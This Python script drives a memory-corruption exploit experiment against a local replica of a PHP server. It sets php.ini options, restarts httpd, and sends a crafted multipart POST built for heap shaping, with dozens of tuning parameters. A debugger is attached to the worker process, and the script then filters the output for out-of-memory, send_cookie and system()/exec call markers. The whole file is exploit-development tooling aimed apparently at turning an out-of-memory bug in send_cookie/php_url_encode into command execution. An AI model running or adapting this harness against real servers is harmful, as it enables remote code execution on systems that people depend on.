"""Drive one A1 (send_cookie/php_url_encode OOM) experiment against the local replica."""
import argparse
import os
import re
import socket
import subprocess
import sys
import time
import types

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import a1_tune
import remote_shape


def send(body, path, host="127.0.0.1", port=8080, chunked=True, timeout=180):
    hdr = (
        "POST %s HTTP/1.1\r\nHost: %s:%d\r\n"
        "Content-Type: multipart/form-data; boundary=%s\r\n"
        % (path, host, port, a1_tune.BND.decode())
    ).encode()
    if chunked:
        hdr += b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
    else:
        hdr += ("Content-Length: %d\r\nConnection: close\r\n\r\n" % len(body)).encode()
    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(timeout)
    raw = bytearray()
    try:
        s.sendall(hdr)
        if chunked:
            for i in range(0, len(body), 65536):
                q = body[i:i + 65536]
                s.sendall(("%x\r\n" % len(q)).encode() + q + b"\r\n")
            s.sendall(b"0\r\n\r\n")
        else:
            s.sendall(body)
        while True:
            c = s.recv(65536)
            if not c:
                break
            raw += c
    except Exception as exc:
        print("RECVERR", repr(exc), flush=True)
    finally:
        s.close()
    return bytes(raw)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--parts", type=int, default=860)
    ap.add_argument("--depth", type=int, default=64)
    ap.add_argument("--key-pad", type=int, default=90)
    ap.add_argument("--fillers", type=int, default=14)
    ap.add_argument("--big", type=int, default=78)
    ap.add_argument("--big-len", type=int, default=8000)
    ap.add_argument("--big2", type=int, default=0)
    ap.add_argument("--big2-len", type=int, default=100000)
    ap.add_argument("--burners", type=int, default=20)
    ap.add_argument("--burner-len", type=int, default=4000)
    ap.add_argument("--fs10", type=int, default=0)
    ap.add_argument("--fs10-len", type=int, default=90)
    ap.add_argument("--fs9", type=int, default=0)
    ap.add_argument("--fs9-len", type=int, default=79)
    ap.add_argument("--d9", type=int, default=0)
    ap.add_argument("--d9-len", type=int, default=65)
    ap.add_argument("--early-d9", type=int, default=0)
    ap.add_argument("--early-d9-len", type=int, default=65)
    ap.add_argument("--early-f5", type=int, default=0)
    ap.add_argument("--early-f5-len", type=int, default=30)
    ap.add_argument("--progress-len", type=int, default=4000)
    ap.add_argument("--d6", type=int, default=0)
    ap.add_argument("--d6-len", type=int, default=30)
    ap.add_argument("--d10", type=int, default=0)
    ap.add_argument("--d10-len", type=int, default=78)
    ap.add_argument("--tail", type=int, default=0)
    ap.add_argument("--tail-len", type=int, default=35)
    ap.add_argument("--tail-long", type=int, default=0)
    ap.add_argument("--tail-long-len", type=int, default=8000)
    ap.add_argument("--drain", type=int, default=0)
    ap.add_argument("--drain-len", type=int, default=7)
    ap.add_argument("--a1-file", action="store_true")
    ap.add_argument("--reorder", action="store_true")
    ap.add_argument("--rand-order", action="store_true")
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--content-length", action="store_true")
    ap.add_argument("--path",
                    default="/test.php?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v")
    ap.add_argument("--log", default=os.path.join(HERE, "dbg_a1.out.txt"))
    ap.add_argument("--raw", default=os.path.join(HERE, "..", "evidence", "local_a1_dbg.raw"))
    ap.add_argument("--secs", type=float, default=45.0)
    ap.add_argument("--no-restart", action="store_true")
    a = ap.parse_args()

    remote_shape.set_ini({
        "session.use_strict_mode": "0",
        "memory_limit": "128M",
        "post_max_size": "8M",
        "upload_max_filesize": "2M",
        "max_input_vars": "1000",
        "session.name": "PHPSESSID",
        "session.sid_length": "26",
        "session.upload_progress.enabled": "1",
        "session.sid_bits_per_character": "5",
        "session.save_path": "",
    })
    if not a.no_restart:
        remote_shape.stop_httpd()
        if not remote_shape.start_httpd():
            print("START_FAIL", flush=True)
            return 2
    child = remote_shape.child_pid()
    print("CHILD", child, flush=True)
    if not child:
        return 2
    try:
        os.remove(a.log)
    except OSError:
        pass
    body = a1_tune.build(a)
    if a.rand_order:
        # Split body on the multipart boundary and shuffle field order except
        # the PHPSESSID field (first) and the trailing boundary.
        sep = b"--" + a1_tune.BND
        chunks = body.split(sep)
        head = chunks[0]
        tail = chunks[-1]
        fields = chunks[1:-1]
        import random
        rnd = random.Random(a.seed)
        rnd.shuffle(fields)
        body = head + sep + sep.join(fields) + sep + tail
    print("BODY", len(body), "parts", a.parts, "depth", a.depth, "big", a.big,
          "blen", a.big_len, "burners", a.burners, "proglen", a.progress_len, flush=True)
    with open(a.log, "wb") as fo:
        dbg = subprocess.Popen(
            [sys.executable, os.path.join(HERE, "dbg_rearm.py"), str(child), str(a.secs)],
            stdout=fo, stderr=subprocess.STDOUT,
        )
        time.sleep(2.0)
        t0 = time.time()
        raw = send(body, a.path, chunked=not a.content_length)
        print("RESP", len(raw), round(time.time() - t0, 2), raw[:200], flush=True)
        try:
            dbg.wait(timeout=a.secs + 8)
        except subprocess.TimeoutExpired:
            dbg.kill()
    txt = open(a.log, "rb").read().decode("latin1")
    keep = re.compile(r"OOM#|URLCALL|HIT#|SEND_COOKIE|RESET_ID|TRACK_INIT|S_OPEN|S_READ|"
                      r"PANIC#|EXC |EXIT_PROCESS|detached|ZIF_SYSTEM|PHP_EXEC_EX")
    print("=== KEY LINES ===", flush=True)
    for line in txt.splitlines():
        if keep.search(line):
            print(line, flush=True)
    open(a.raw, "wb").write(raw)
    return 0


if __name__ == "__main__":
    sys.exit(main())
